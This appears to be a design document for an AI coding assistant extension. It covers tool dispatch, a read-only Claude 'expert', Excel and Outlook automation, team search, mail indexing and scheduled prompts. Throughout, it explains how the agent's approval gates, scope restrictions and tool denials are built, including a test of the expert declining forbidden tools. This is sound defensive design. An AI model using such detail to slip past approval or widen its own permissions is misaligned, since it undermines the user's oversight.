- **`call_tool(name, arguments)`** — one entry point, always present, byte-identical whether
  the workspace hides three tools or three hundred. `agent/dispatch.test.ts` asserts that
  directly, building two registries of wildly different size and comparing the serialised
  definitions.
- Tools registered `dispatchOnly` are **fully registered but unadvertised**. The prefix does
  not grow with the catalogue, and it does not *change* within a session either.
- **`search_docs`** returns schemas as tool *results*, mid-conversation, where they cost
  nothing at the prefix — precisely the carve-out this section already made.

So the prefix ends up *more* stable than before, not less. The banned design made the tool
block a function of the turn; this makes it a constant.

**`dispatchOnly` is a prompt-size control, not a security control.** A hidden tool is still
callable by name. Withholding a *capability* is what modes and the approval gate are for, and
collapsing the two would be a real mistake.

**Both are on by default now (2026-08-2x), and skills go through the same mechanism.** The user
asked for search-the-tool-first to be the normal way to work, and for skills to be found the same
way rather than listed. `dispatcherEnabled()` and `skillRetrievalEnabled()` in `config/schema.ts`
own that default — `retrieval?.dispatcher !== false`, so absent means on and the config file stays
sparse. Skill retrieval is **tied to** the dispatcher rather than independent of it: `search_docs`
is what finds a hidden skill and is only registered when the dispatcher is on, so hiding skills
without it would make every skill unreachable.

**Nothing may decide that default by reading the key.** Two places did — written when the default
was off, correct then, silently wrong after the flip: tools were hidden by one path while the
automatic documentation reindex returned early in another, so `search_docs` had no index and
degraded to matching names. That is what "I have to tell it which tool to use" looks like from the
outside. `config/retrieval.test.ts` now reads `bridge.ts` and fails on any surviving direct read,
because the defect is a decision *not reaching* the owner, which no test of the owner can see.

The other two original objections stand as warnings rather than blocks: a silent miss is
still a silent miss, so `search_docs` supplements `read_file` and never replaces it, and the
embedding dependency is why the whole feature is opt-in and ships disabled.

---

## 12b. The Claude CLI expert (0.2.0)

A cheaper primary model can consult Claude through its CLI, via the `ask_expert` tool.
User-requested, to get strong-model quality on hard problems without paying strong-model
rates for routine work.

**Read-only by construction, and this is the load-bearing decision.** Claude may `Read`,
`Grep` and `Glob` the workspace so it gathers its own context; it may not edit or run
anything (`--disallowedTools Bash,Write,Edit,…`). A second agent mutating the repository
would sit entirely outside Light Code's approval gate, which is precisely what §8 and
invariant 8 exist to prevent. It is also the cheaper design — an agentic Claude session
costs many times a single consultation, and spending less is the whole point.

The full-agent alternative (proxying Claude's own permission prompts into our approval UI
via `--permission-prompt-tool`) was considered and rejected on both counts. **Do not
implement it without an explicit decision**; tools Claude requests and is refused are
reported in the tool result instead, so nothing is hidden.

- The question goes on **stdin, never argv** — it is model-generated text, and §16 forbids
  interpolating that into a command line. The Windows `.cmd` shim is invoked through
  `cmd /c` with the prompt as a separate argument rather than `shell: true`.
- **`expert` is user-scope only** (invariant 5). `expert.path` names an executable, so a
  workspace able to set it would run a program of its choosing on panel open — the same
  threat as `python.uvPath`. `enabled` is covered too, so a repo cannot switch on paid API
  calls by itself.
- Off by default. Nothing is spawned and nothing is spent until the user enables it.
- Cost is surfaced per consultation, in the tool result and in the tab. A number nobody
  sees cannot be managed.
- **The price is measured on the machine, not assumed from published rates** (`expert/pricing.ts`).
  A button in the Expert tab runs two trivial consultations — one cold, one resumed — records
  `coldUsd`/`resumedUsd`, and stores them so Junior mode plans in *this* deployment's numbers. It
  exists because a corporate plan may account for credit differently, and the documented $0.187 is
  from one machine on one plan, and a different plan can price both the cold start and the resume
  an order of magnitude away from it — which is exactly why the number is measured rather than
  assumed. **Do not hard-code a ratio anywhere**, and do not treat the figure above as typical.
- **`resumeWorked` is why that measurement is trustworthy.** If the CLI returns no `session_id`,
  the second sample is also a cold start, and two cold starts look exactly like a session that
  saves nothing. The flag records whether a resume actually happened, and `describePricing()`
  refuses to present a ratio when it did not — the honest reading of that number is "unknown",
  not "no benefit".
- **What the mode saves is reported as a floor, never as an estimate** (`expert/savings.ts`,
  0.40.0). The Expert tab shows today / 30 days / all time, and the working is on the page.
  Two components, both priced from the local measurement: turns the cheap model handled alone
  (each at `resumedUsd`, the cheapest an expert turn can possibly be) and cold starts avoided by
  resuming (`coldUsd - resumedUsd`, clamped at zero). **What the strong model would have charged
  to do the work itself is deliberately not counted** — nothing can know it, so no multiplier is
  applied. That is why every figure says "at least".
  With no measurement the panel shows a dash: zero would read as "this saved you nothing", which
  is a claim and the wrong one. This is what §12b's old "roughly 40–70%, order-of-magnitude only"
  was waiting for — **do not replace the floor with that guess.**
  The log is `expert-events.jsonl` in storage, **one JSON object per line on purpose**: an array
  would mean read-modify-write on every consultation, which is the shape that corrupted
  `config.json` (§15), and a torn final line costs one event rather than the history.
- **Keep-alive** (`expert.keepAlive`, off by default) pings a live session every fifty minutes
  against the one-hour cache TTL, so a lunch break does not cost a cold start. It never *starts* a
  session, stops when the task's budget is spent, and its cost is counted in the meter — a
  background timer that spends money invisibly is the version of this nobody should trust.
- Detection falls back to the npm prefix when the bare command is not on PATH. **This is an
  observed failure, not defensive padding:** an editor started before `npm i -g` does not
  see the new binary, so the user installs it and is still told it is missing.

**What actually happens when the expert wants a forbidden tool** — measured against CLI
2.1.227, because the answer was not what the code assumed:

- **It is never offered the tool, so there is nothing to refuse.** Asked to run a shell
  command it replies "I don't have a Bash tool available in this session" and adapts. Asked
  to write a file: "Write is disabled for this session, in subagents as well as here" — the
  restriction holds through subagents too.
- **It does not prompt and does not hang.** The provoked cases returned in 9s and 34s
  against a 120s timeout. This matters because a consultation runs inside another agent's
  turn, where no one is present to answer a prompt.
- **`permission_denials` came back empty** in every case, since nothing was
  requested-and-refused. `deniedTools` is therefore usually empty; it is kept for the case
  where a tool *is* offered and declined, not as the main reporting path.
- Nothing was written to the probe workspace.

**Also verified on Windows:** detection through the `.cmd` shim, a live consultation, and
the reported cost. **Untested:** non-Windows shim layouts.

## 12c. Excel and Outlook (0.42.0)

The assistant can attach to the Office applications **already running** on this machine. Requested
directly, and opt-in: `office.excel` and `office.outlook`, both off, in Settings -> Tools.

- **A live application, not a file.** The question people have is about the workbook in front of
  them, with unsaved edits. That is also why nothing here opens or saves a file.
- **`office` is user-scope only** (invariant 5), and it is the sharpest entry on that list after
  `expert`: a repository able to set it would read your mail and your open spreadsheets the moment
  you opened the folder.
- **Windows only.** The worker was **powershell.exe (5.1)** until VS Code 0.270.0; it is now the Rust
  helper's `fire-fs office` mode (§12bw) - the PowerShell-specific notes below are history, their rules
  are kept in `office.rs`. Elsewhere the tools are absent rather than present and failing.
- **Neither app is ever launched.** Measured, not assumed: the first live test hung for a full
  60s timeout because `New-Object -ComObject Outlook.Application` *starts* Outlook. Both are
  attach-only now and say so.
- **`excel_trace_cell` is the feature that justifies the rest.** It walks a formula back through
  its precedents, across sheets, to raw input — the "why is this #DIV/0!" question. Excel's own
  `Precedents` covers only the current sheet, so cross-sheet references are also read out of the
  formula text.
- **VBA debugging is three tools, ordered by how much they risk** (0.44.0, and the user's
  constraint was explicit: nothing changes without approval). `excel_check_macro` is static — it
  changes nothing and reports *every* fault rather than the first, which is all running gives you.
  `excel_evaluate` computes a formula in the workbook's context without writing it anywhere.
  `excel_run_macro` executes, so it is `command`, always asks, is never available to a schedule,
  and its **preview fetches and shows the macro's own source** — invariant 8 applied to somebody
  else's code rather than to a diff we computed.
  **COM cannot drive the VBA debugger**: no breakpoints, no stepping, no locals while stopped.
  Say so rather than implying otherwise.
- **A named line is usable evidence** (0.44.1): `excel_read_macro` returns numbered source in the
  VBA editor's own numbering with `aroundLine` marking the line, and `excel_check_macro` quotes
  that line back and ranks findings by distance from it — ranked, never filtered, since the cause
  is often nowhere near the symptom. Before this the source was an unnumbered blob and the model
  had to count, which it does badly.
- **Two faults that only running it could find**, both now pinned by tests: an Excel error value
  arrives over COM as a signed integer (`#N/A` is -2146826246) and reads as a number a formula
  produced; and with the Trust Center setting off `VBProject` returns **null rather than
  throwing**, so every caller reported "no VBA modules" when the truth was blocked access.
- **`excel_write_macro` is in `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES`.** VBA runs on
  the machine as the user and nobody reviews a macro afterwards; that is section 13's argument
  exactly. The approval shows the code, and the workbook is left **unsaved** so it can be run
  before being kept.
- **The session picker needed no UI.** `excel_sessions` lists what is open and the model asks with
  `ask_user_form` (section 6b), which already renders a themed dropdown.
- Model-supplied text never reaches a command line (section 16): requests are JSON on stdin, and
  every value is passed as an *argument* to a COM method. `office.test.ts` asserts no
  `Invoke-Expression` survives in the script.
- **The script must stay pure ASCII.** Windows PowerShell decodes a BOM-less `.ps1` as ANSI, so one
  em dash in a comment was a parse error and a worker that never started. The runtime writes a BOM
  *and* the generator refuses non-ASCII *and* a test asserts it — three belts, because the symptom
  is a timeout that points nowhere near the cause.
- **PowerShell scoping cost a debugging round too:** a nested function assigning to an enclosing
  array creates a local copy, so the first trace returned empty with no error. `$script:` scoped.

- **Attaching to Excel cannot rely on `GetActiveObject`** (0.52.0, reported: "it just tells me
  there is no open session"). Measured on a real machine with a workbook plainly on screen:
  `GetActiveObject('Excel.Application')` failed with MK_E_UNAVAILABLE, and then started working
  once a second workbook was added. Excel registers its **Application** object in the Running
  Object Table only sometimes; it registers the open **workbook** every time. So the workbook
  moniker is bound instead and its `.Application` taken, which is the same object by another road.
  The ROT helper compiles on first use only (696ms, then 15ms a lookup), so the path where
  `GetActiveObject` works pays nothing for it.
  **And a failed attach now distinguishes its causes.** "Open it first" said to somebody looking at
  an open spreadsheet destroys trust in every later answer. If the process is running and still
  unreachable, a privilege-level mismatch is named as the likely cause - offered, not asserted,
  which is the lesson from the Outlook timeout that sent the user hunting a dialog twice.
- **A path whose *resolution* is refused is not a path that is missing** (0.53.0, reported: "not
  able to read the file from shared path, says not permitted"). `fs.realpath` opens a file to
  resolve it, and on a corporate share that open is often refused where *reading* is not. Measured:
  an admin share and a protected system file both give `EPERM: operation not permitted` - the
  user's words, verbatim, straight out of Node. `EPERM` was not among `confine`'s unresolvable
  codes, so it escaped as a raw errno, `resolveToolPath` rethrew it, and **the out-of-workspace
  prompt never appeared** - the user was refused a file they could have read, with no way to say
  yes. `EPERM` and `EACCES` now behave like the other unresolvable codes.
  **The cost is written into `confine.ts` rather than glossed:** the ancestor walk resolves what it
  can and appends the rest, which for `ENOENT` loses nothing because a missing path cannot be a
  symlink, but for `EPERM` it can - a link whose resolution is refused is judged by where it sits.
  Accepted because containment, the deny list and the approval prompt all still run, and before the
  change *none* of them did: the error escaped first. **Verified: the deny list is still consulted
  before the user is asked**, so invariant 6 stays absolute.
  Note UNC itself was never the problem - `realpath`, `normalizeWindowsPath`, `isWithinRoot` and
  `confine` were all measured working against a real `\\host\share` path, and Excel opens
  over UNC fine. Check the error code before suspecting the path syntax.
- **A workbook can be opened by path** (0.52.0, user-requested), and `excel_open_workbook` is the
  **only** thing here allowed to start Excel. The attach-only rule is about refusing to *guess* -
  answering "the spreadsheet I have open" with a second invisible copy holding a file lock. When
  the user names a file there is nothing to guess at, and refusing only means they open it by hand
  and ask again. Excel is made visible, the file opens read-only by default, and **automation
  security is forced to disable-all while it opens**, so investigating a workbook cannot execute
  the `Workbook_Open` macro it may carry; running a macro stays a separately approved act. The path
  goes through `resolveToolPath`, so the deny list and the out-of-workspace prompt apply as they do
  to `read_file`. `office.test.ts` pins that `New-Object -ComObject` appears in no other routine.

- **Reading a range is two COM calls, not four per cell** (0.49.0). The first version asked each
  cell for Address, Text, Formula and Value2 — every one a cross-process call. Measured: 400 cells
  took **2.2 seconds** against **7ms** for the same block as array properties, **315× slower**, and
  at the cell cap it ran past the timeout entirely. Reported as Excel "timing out" and "might be
  busy"; Excel was neither, it was being asked eight thousand questions one at a time.
  `Text` has no array form, so exact formatted text is fetched per cell only for a small range and
  derived beyond it — and the result says which happened, because a currency column quietly losing
  its currency should be stated rather than discovered.
- **Tracing a cell follows blocks, not cells** (0.51.0, reported: "excel investigation still not
  good, timeout later, even with increased timeout"). The trace enumerated `Precedents` one cell
  at a time and recursed into every one, so `=SUM(A1:A2000)` — an entirely ordinary formula — was
  2000 nodes, each costing four property reads and a `Precedents` call of its own. Measured:
  **9.3 seconds merely to list them**, before any of that.
  **This is why raising the timeout changed nothing, and the shape of that is worth keeping.** The
  cost was not a slow step waiting to finish; it was a fan-out, so every extra second bought a few
  more of thousands of nodes. A timeout is the right instrument for something slow and the wrong
  one for something that does not terminate in a useful time — when raising it does not help,
  stop raising it and count the round trips.
  `Precedents.Areas` returns contiguous **blocks**: the same formula is one area, `Data!A1:A2000`,
  in 755ms, and the whole five-level trace now runs in about a second.
  **The grouped answer is also the better answer**, which is the part not to undo. A single-cell
  precedent is still followed, because that is the chain an investigation walks. A range is
  described in one bulk `Value2` read — how many cells, how many numeric, and *which cells are in
  error, by address*. Nobody wanted two thousand nodes; they wanted to know that `A57` is the
  `#DIV/0!`. So the fix that made it fast is also the one that made it answer the question.
  Two smaller things went with it: the cross-sheet pattern now matches a **range**, where before it
  matched a single cell only — so `=SUM(Data!A1:A500)` traced back to nothing at all — and a range
  node is rendered in its own shape, because a summary carrying no `text` printed as `displays ""`
  and read as an empty cell.
  `officeTrace.test.ts` pins the enumeration by reading `worker.ps1`, since a correct-but-unusably-
  slow trace is invisible to any test of what it returns — the same reasoning as
  `config/retrieval.test.ts` reading `bridge.ts`.
- **A timeout can be set on any single tool** (0.50.0), from the row in Settings → Tools, and it
  is **enforced in the agent loop** rather than by each kind of tool — so a built-in, and anything
  added later, is covered without knowing the mechanism exists. It **aborts the tool's signal**
  rather than only abandoning the wait: a race that walks away leaves ripgrep scanning and the
  command still writing. What cannot be cancelled is at least bounded, and the message says the
  work has not been undone rather than implying it has.
  Resolution is most-specific-first — the tool, its server, the global one — and `timeouts.ts`
  owns it so the loop and the Tools tab cannot disagree about which number applies. **MCP keeps
  its own store**, inside the server entry keyed by the bare name, because that is where a pasted
  config puts it; everything else goes to `tools.timeouts`. One store per kind, not two for one
  fact. The row shows the *resolved* number, and colours it only when the tool owns it — otherwise
  clearing the box would look like it changed nothing.
- **One tool timeout covers everything** (0.49.0): `tools.timeoutSeconds`, the fallback beneath
  per-tool and per-server limits, applying to MCP, Python, Excel and Outlook alike and to whatever
  comes next. "Everything on this machine is slow" is a property of the environment, not of any
  one tool, and there was nowhere to say it once. Read through a function everywhere, so raising it
  applies to the next call rather than after a restart — which is when it matters, since the reason
  anyone raises it is that a call just timed out.
- **MCP timeouts resolve most-specific-first** (0.46.0): a tool's own limit, then the server's,
  then the SDK's default. Per-server alone was the wrong shape — twenty quick lookups and one
  four-minute report on the same server, and raising the server limit to suit the slow one meant
  a genuinely hung quick call hung for four minutes too. Keyed by the **bare** tool name, matching
  `disabledTools`, so a server's two per-tool settings are keyed alike.
- **Mail keeps its colours** (0.45.0, reported: "it can't see colours in the email content"). `MailItem.Body` is the plain-text rendering and drops all formatting — which in work
  email is often the message: the red line is the failure, the highlight is the changed cell.
  Handing over `HTMLBody` would have been worse, since an Outlook body is thousands of tokens of
  `mso-` markup. `office/mailFormat.ts` extracts the text and annotates **only what departs from
  the default**, listing the colours once at the top so the notation explains itself.
  Colours are matched on the **worst channel**, not summed distance: the first version called a
  brown "grey", and a wrong name defeats the purpose more thoroughly than a hex would.
- **Enumerating a mailbox must not read item counts** (0.44.3, from real use). The recursive
  walk read `$Folder.Items.Count` per folder — instant on a cached mailbox, a server round trip
  each on Exchange online, and past the timeout at a few hundred folders. Counts are opt-in now,
  the default depth is 2, and the walk is capped and says when it truncated.
  **The timeout message made it worse by asserting a cause**: it said a dialog was "usually" the
  reason, the assistant relayed that as fact, and the user went looking for a popup that did not
  exist — twice. It now offers causes in order and says not to claim a dialog unless one is
  visible. A confident wrong diagnosis costs the user a search as well as the failure.
- **The documentation index can be rebuilt per kind** (0.44.3), from wherever each thing changes:
  Skills tab for skills, MCP tab for tools, Search tab for either. The load-bearing detail is the
  stale sweep — it deletes everything the freshly built corpus lacks, so an unscoped partial run
  would delete every skill while reindexing tools. It filters on the `tool:`/`skill:` id prefix,
  and each kind keeps its own fingerprint. `rag/partialIndex.test.ts` pins both.
- **Outlook folders are listed recursively** and searching takes `withinMinutes` (0.42.1). The
  first version listed only the top level, so a nested folder was reachable by path and
  impossible to discover — reachable-but-invisible is the same failure as absent.

- **Workbooks can be created, saved, and restructured** (0.97.0, requested directly). Three tools:
  `excel_create_workbook`, `excel_save_workbook` and `excel_sheets` (list / add / rename / delete /
  copy / move). All three are `edit`, in `ALWAYS_ASK_TOOLS`, and in `NEVER_AVAILABLE_TO_SCHEDULES`.
  - **Create is the second routine allowed to start Excel**, joining `excel_open_workbook`. The
    attach-only rule is about refusing to *guess* — answering "the spreadsheet I have open" with a
    second invisible copy holding a file lock. A workbook that does not exist yet cannot be
    attached to, so there is nothing to guess at, and refusing would only mean the user creates it
    by hand. `office.test.ts` pins the set of routines that may launch, and its comment has to
    stay true of anything added to it.
  - **Create saves; nothing else does.** Every other write leaves the workbook dirty on purpose,
    so closing without saving is the undo — and that is the only undo this product has over
    somebody else's spreadsheet. A file that did not exist a moment ago has nothing to lose, and
    the request was to create *files*: an untitled `Book1` on screen is not one.
  - **Saving is therefore its own tool, approved separately.** Folding it into `excel_write_range`
    would spend the escape hatch without asking. Saving *in place* is deliberately not confined to
    the workspace — it writes back to a file the user opened themselves, creates nothing, and
    confining it would make the tool useless for the workbook somebody is actually looking at,
    which is on a share more often than not. Saving *a copy* names somewhere new, so it goes
    through `resolveToolPath` like every other write.
  - **The file format is named, never inferred.** `SaveAs` with no format argument writes whatever
    the workbook currently is, so saving a new workbook as `report.csv` produces an xlsx *called*
    `report.csv` — silent where it is made, read as data corruption wherever it is opened next.
  - **Excel's own dialogs are suppressed around every call that raises one, and restored.** "Replace
    the existing file?", "data may be lost in this format", "are you sure you want to delete this
    sheet?" — with nobody to answer, the call does not fail, it *hangs* until the tool times out
    and is reported as Excel being slow. Restoring matters as much: leaving alerts off would disarm
    the confirmations the user gets working in Excel by hand afterwards.
  - **Neither create nor save-a-copy will replace a file without `overwrite`.** Once alerts are
    suppressed Excel does it without a murmur, and "make me the March report" landing on February's
    is not a mistake that announces itself.
  - **`excel_sheets` is one tool with six actions**, which is §17's rule and also the honest shape:
    six verbs over one noun sharing every argument, where six tool descriptions would differ by a
    word and a model discriminates on exactly those descriptions. Deleting shows **what is on the
    sheet**, read live — invariant 8 applied to the thing being destroyed, because "delete Sheet3"
    says nothing about whether Sheet3 holds the source data for every formula in the file. A
    failure to read it degrades to saying so rather than blocking the prompt, since a preview that
    throws would become a delete nobody was asked about.
  - **Deleting the last sheet is refused here rather than left to Excel.** Excel refuses too — in a
    dialog, which with alerts suppressed means the call does nothing and reports success.

  - **A DFS path is used as written** (0.153.0, reported: DFS share "access denied" for its owner while a
  NAS share worked). `realpath` answers a DFS path with the target server's, and every tool - the Rust
  helper too, which is handed the same path - opened that target directly. `asWrittenWhenRedirected` in
  `fs/confine.ts` keeps the written path when resolution lands on a *different UNC server or share*, or
  when a mapped network drive letter resolved to UNC; roots are compared the same way. A local path and
  a hop within one share are still followed, so a workspace symlink is judged by where it lands.
  `confineDfs.test.ts` drives the shipped function with the path pairs Windows produces; **not verified
  against a real DFS namespace**.
- **`grep_files`** (fire-fs `search`, 0.153.0): content search across several roots or shares at once,
  name/extension/date filters first, UTF-16 decoded, and **every unreadable path with Windows' reason**
  (`WalkOutcome.error_samples`, also in `find_files`) - a count alone hid what was denied. Advertised,
  not offloaded: search is core. `search_files` (ripgrep) stays the workspace search.

**Not verified against real Excel.** The worker half is pinned by reading `worker.ps1`, as
  `officeTrace.test.ts` does, and the tool half by a fake bridge. Creating, saving and deleting a
  sheet against a live Excel is the first thing to check.

**Verified against real Excel 16.0**: sessions, range reads, a three-level cross-sheet trace that
correctly identified a zero divisor as the source of a `#DIV/0!`, and `excel_evaluate` returning
`#N/A` and `#NAME?` for failing formulas.

**Not verified, and both for the same reason:** `excel_run_macro`, `excel_read_macro` and
`excel_check_macro` against a real module, because **"Trust access to the VBA project object
model" is off on the development machine** and turning it on is a change to someone's security
settings that no build step should make. The blocked-access path *is* verified — it produces the
message naming the setting. **Outlook's search and read are verified only as far as the
attach-refusal message**; they have never run against a live mailbox.

---

## 12e. Team-wide codebase search (0.53.0)

A team indexes into one OpenSearch cluster and wants to search each other's work. The
requirement that shaped it was not the searching — it was the user's second sentence: *"more
importantly LLM model should not get confused with code it finds in the search and it doesn't
find it in the local as it belongs to different user or project"*.

- **Everyone still writes to their own index.** `embedder.indexAlias` is added to each index as
  it is created, and querying the alias fans out across all of them. Sharing one index instead
  would make every person's re-index disturb everyone else, and there would be nothing to
  attribute a hit to.
- **`search_codebase` takes `scope`** — `mine` (default) or `team`.
- **Locality is checked on the filesystem, never inferred from the owner field.** Every hit is
  tested for whether that path exists in this workspace; anything absent is marked
  `NOT IN THIS WORKSPACE` and carries a standing instruction not to call `read_file` on it.
  Attribution is a *label*: absent on anything indexed before it existed, and wrong the moment
  two people configure the same index name. Whether `read_file` will succeed is a **fact about
  this disk**, and twenty-five stat calls settle it. This is invariant 8's habit applied to a
  search result — report the ground truth rather than the description of it.
- **Locality is three-valued.** `undefined` means *could not check*, which is the Search tab
  running the tool with no filesystem. Marking every hit remote there would be a confident false
  statement of exactly the kind the feature exists to prevent, so only a definite `false` warns.
- **Owner filtering is pushed into the engine on all three backends**, not applied to results. A
  post-filter turns a request for ten of your own chunks into however many of the global ten
  happened to be yours — on a team index frequently none, which is indistinguishable from
  nothing being indexed. It is applied even against your own index, because two checkouts can
  be configured to share one.
- **An existing index does not have to be re-indexed.** A button attaches the alias in place and
  `attributeUnowned` stamps an owner onto chunks that lack one with `_update_by_query`. The
  script fills the field **only where it is missing**, which makes it idempotent and means it can
  never relabel a colleague's code as yours. `conflicts=proceed`, because a long run against a
  live index will meet a concurrent write and skipping that document is right.
- **Team scope is OpenSearch-only and absent elsewhere rather than emulated.** Qdrant and Chroma
  have no alias; fanning a query across collections and merging scores that are not comparable
  would be a feature that only looks like it works. Same rule `search_opensearch` follows.
- **`retrieval.stores` sends each corpus to a different store** — `codebase`, `docs`, `mail` —
  falling back to `activeVectorStoreId`. Phase 8b always said "selectable per data type"; the
  case that forced it is team code in a shared cluster and personal mail in a local Qdrant.
  `storeIdFor()` owns the fallback, because the alternative is every call site remembering it
  and one of them not doing so.
- **A derived index name carries the owner, not just the workspace path** (0.101.0).
  `codebaseIndexName()` hashed the absolute path alone, which is collision-free between *projects*
  and not between *people*: two colleagues who both clone to `C:\dev\payments` — a standardised
  build, not an exotic one — derived the same name and wrote to the same index. Nothing would have
  looked broken, because owner filtering still attributes hits correctly; it would just have been
  slower and noisier for everyone for ever, with no symptom pointing at the cause.
  `rag/indexNaming.ts` owns the derivation now: `<prefix>-<owner slug>-<digest>`, with the
  **normalised owner in the digest as well as the slug**. That second part was wrong in the first
  version — the slug was hashed, so `A Smith` and `a.smith` collided in the digest exactly as they
  do in the name, which is a readable name that misleads. Its own test caught it.
  One-time cost, taken deliberately before more people had indexes to rebuild: every derived name
  changes, so the next run re-embeds and the old index sits in the cluster until somebody removes
  it. An explicit `embedder.indexName` and every alias are untouched, so team search is unaffected.
- **`identity.owner` is user-scope only** (invariant 5), defaulting to the OS user name resolved
  at the host boundary. A repository able to set it could attribute what it indexed to a
  colleague — the sort of claim nobody thinks to go and check.
- **A connection's type must match its server** (VS Code 0.206.0, reported: "Could not read collection
  … (HTTP 400)" while Test connection passed, and renaming the project changed nothing). The add form
  starts on Qdrant; a team's OpenSearch address saved that way answers Qdrant's `/collections/<name>`
  with OpenSearch's 400 "no handler found". Test connection pinged as OpenSearch whatever the type, so
  it passed. `rag/serverKind.ts`: `identifyServer` recognises each backend from its own answers,
  `probeVectorStore` is Test connection in the connection's type (root first, then the type's own
  check), and Qdrant/Chroma failures append "answers like OpenSearch, but this connection's type is
  Qdrant" (`RestTransport`'s `explain`). Each row in Settings → Search shows its type.

---

## 12f. Indexed mail, and the questions embeddings cannot answer (0.54.0)

Requested for a support mailbox where subjects carry `[OK]` or `[ALERT]`: index configured
Outlook folders, keep them current automatically, and answer *"any alerts in the past N hours"*,
*"does this alert happen every day around the same time"*, *"was a similar one sent last week on
the same day"*.

- **The vector store holds meaning; a local sidecar holds facts.** Those questions are
  **temporal**, and embeddings are actively bad at "between 02:00 and 03:00 on the last four
  Tuesdays" — a nearest-neighbour search returns something plausible, ranked, and wrong, with
  nothing to indicate it. So received time, folder, sender and the tag are exact, filtered
  exactly, and never go through an approximate lookup. A semantic query only **ranks** what the
  exact filters already produced. It also avoids inventing a range-filter language across three
  backends, which §11 names as a silent-failure source.
- **Two tools, not one, and that is what keeps the second honest.** Folded together the model
  would run a semantic search and eyeball timestamps — which is exactly how "yes, every day at
  three" gets said about four messages spread over a fortnight. `mail_patterns` counts, and
  reports a **spread**: a median alone would claim a schedule for something arriving at 03:00 one
  day and 15:00 the next. Distances are measured **around the clock**, so a midnight job is not
  reported as having no pattern.
- **`parseStatusTag` is deliberately narrow.** It knows `[OK]` and `[ALERT]` and nothing else.
  Guessing that `[WARN]` means alert would silently reclassify a mailbox nobody described, and no
  status is a better answer than a wrong one.
- **`normaliseSubject` strips numbers, never words.** Two nightly failures are the same alert at
  03:14 and 03:16; `Disk 90% on host A` and `host B` are not the same thing.
- **Syncing is incremental per folder**, not from one global mark — a folder added later would
  otherwise resume from the newest message in a *different* folder and silently skip everything
  older. The resume point is **one second early**, because Outlook restricts inclusively at second
  granularity: re-fetching a few known messages is free, losing one is not.
- **Embedded before recorded.** Recording first would mark a message done even when the embedding
  failed, leaving it permanently absent from semantic search with the facts complete and the
  meaning quietly missing.
- **Retention is in months**, because "keep six months" is a decision someone can make about
  their own mailbox and "keep 200MB" is not. Pruning removes **vectors before facts**, so nothing
  is orphaned. `monthsBefore` clamps to a real date: `setMonth` on 31 March gives **1 October**,
  not 30 September, which for retention errs towards deleting more than was asked — found by a
  test rather than reasoned about.
- **`open_email` is `command` and always asks.** It puts a window on somebody's screen. Small, but
  not nothing.
- **`mail` is user-scope only** (invariant 5): it names folders of the user's mail to read and
  embed — the same threat as `embedder`, with their correspondence as the payload. Off by default,
  the timer stops entirely when unticked, and the UI states what is sent where *above* the switch.

**Verified against the logic, not against a live mailbox.** The harvest and display paths have
never run against real Outlook mail; that remains the first thing to check.

---

## 12g. A shared skills pool, and scheduling from the chat (0.54.0)

**Skills get their own collection** rather than sharing the `-docs` index. For one user sharing
is right — `search_docs` looks through both. It stops being right the moment a team alias points
at it: tool documentation describes *this install's* registry, is rebuilt wholesale on every
change, and its stale sweep deletes whatever the fresh corpus lacks, so fanning it across a team
means one person's reindex racing another's deletions. Skills are authored deliberately and are
valuable precisely because they came from somebody else.

- Everyone publishes to their **own** collection; `embedder.skillsAlias` makes them searchable
  together. Separate from `indexAlias` because pooling what you have *taught* the assistant and
  pooling your *source* are different decisions.
- **The body is stored**, unlike a codebase chunk. A colleague's skill has no file here to read
  afterwards, so the index has to be the whole answer — affordable because a skill is a page of
  prose. `search_team_skills` says so rather than inviting a `read_file` that would fail.
- **Collision detection matches the name exactly**, not by similarity. "Does this already exist"
  is an exact question, and a semantic near-miss answering it would tell someone a colleague owns
  something they do not. It reports **after** the write and never blocks: the ask was to be told,
  and a team where nobody may name a skill someone else named would be worse than one with two
  called `deployment`.

**`schedule_prompt` sets one up from the chat**, and the load-bearing rule is §6b's: **the form
collects, it does not authorise.** What this form collects *is* a list of granted capabilities, so
reading the ticked boxes as consent would let a persuasively-described form grant a 3am job
`execute_command`. Two steps instead: the form gathers a proposal during `preview`, and the
ordinary approval gate shows the **resulting schedule** — prompt, cadence, and every tool it could
use — computed from what will actually be written.

- A dismissed form creates **nothing**, rather than falling back to a guessed cadence.
- `schedule_prompt` is itself in `NEVER_AVAILABLE_TO_SCHEDULES`: a run that could create schedules
  could grant its successor wider tools, turning a bounded allowlist into a ladder.
- **`multichoice` is `ask_user_form`'s sixth field type**, added for this. §6b requires a reason:
  the alternatives are a `list` the user types tool names into — where a typo is a silently
  missing permission — or forty checkboxes, which exceeds the field cap. It carries a **filter**,
  asked for directly ("else it will be difficult when there are many tools"), and **filtering
  never changes the selection**: a tick that vanished because you typed would be a permission
  silently withdrawn, discovered when the job failed overnight.

---

## 12d. Per-project settings, and schedules that stay put (0.47.0)

**Settings may vary by project without a repository being able to set them.** Invariant 5 is about
*who writes a value*, not about whether it may vary — and `approvals` has made exactly that split
since Phase 4 (scoped per workspace, stored user-side, keyed by path). `config/workspaceOverrides.ts`
generalises it: `workspaces` in user config, keyed by workspace path, applied in `ConfigManager` so
every read sees the same answer.

- **`OVERRIDABLE_KEYS` is an allow list**, so a key added later defaults to global rather than
  silently gaining a per-project dimension nobody designed. Credentials, `profiles`, `tls`,
  `certDir`, `office` and `expert` are absent on purpose: they describe the machine.
- Nested blocks merge one level. A project naming its own `python.venvPath` means "this project's
  interpreter", not "and no uv path at all".
- Keys are resolved and case-folded, which is the trap `approvals` hit: on Windows one folder
  arrives spelled two ways and a JSON key is exact.
- **The mechanism shipped one release before anything could reach it** (0.47.0 → 0.48.0), which
  from the outside is the same as not having it — the identical gap as the `always: true` skill
  flag. Each search connection has a **Use in this project** button beside **Use in chat**, and
  the Search tab lists what this project has overridden with a way back to the defaults. Two
  buttons rather than a button and a checkbox: "use this" and "use this here" are different acts,
  and a checkbox that changes what a neighbouring button does is a control people distrust after
  getting it wrong once.
  Verified by running it: two folders, one on OpenSearch and one switched to Qdrant, neither
  affecting the other and the shared store list untouched.

**Schedules are bound to their project and claimed before they run.** Two separate faults:

- They were one global list, so a schedule written against project A fired in whichever project
  was open — its prompt, its granted tools, someone else's files. `scheduleAppliesHere` fixes it.
  An absent `workspaceRoot` still means "anywhere", because binding old schedules to whatever
  happened to be open at upgrade would have stopped them with no explanation.
- Two **windows on the same project** each have their own timer, so both ran it at once. A run
  claims its schedule with a file created `wx` — one atomic operation, so a race has one winner.
